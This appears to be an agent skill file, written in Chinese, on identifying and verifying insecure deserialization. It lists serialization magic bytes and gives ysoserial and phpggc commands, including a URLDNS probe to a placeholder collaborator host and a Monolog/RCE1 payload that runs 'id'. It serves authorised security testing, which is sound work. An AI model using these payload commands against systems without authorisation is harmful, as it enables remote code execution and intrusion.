---
name: deserialization
description: "反序列化特征识别与依赖核查"
---

# 反序列化识别与验证

- **先验魔数与依赖，无依赖禁盲打全量 gadget**：PHP (`O:4:`/`a:2:`)、Java (`rO0AB` / hex `ac ed 00 05`)、.NET (`AAEAAAD/////`)、Python pickle (`\x80\x04`/`\x80\x05`)；无源码/classpath 证据时只做识别与上报。
- **Java 优先无依赖 `URLDNS` 探活**：确认会反序列化后再按目标依赖选链；`phpggc` 必须带 `2>/dev/null` 过滤 PHP 8.4 警告；`ysoserial` 优先 Java 11。

```bash
printf '%s' '<B64>' | base64 -d | xxd -l 32
ysoserial URLDNS 'http://<COLLAB_DOMAIN>/probe' > /tmp/yso.bin && xxd -l 8 /tmp/yso.bin
phpggc -l 2>/dev/null | grep -iE 'laravel|symfony|monolog|guzzle' | head -20
phpggc Monolog/RCE1 system 'id' 2>/dev/null > /tmp/phpggc.txt
```
- **判据**：`URLDNS` 收到带外请求或只读命令回显（仅「报错变化」不算利用成功）。

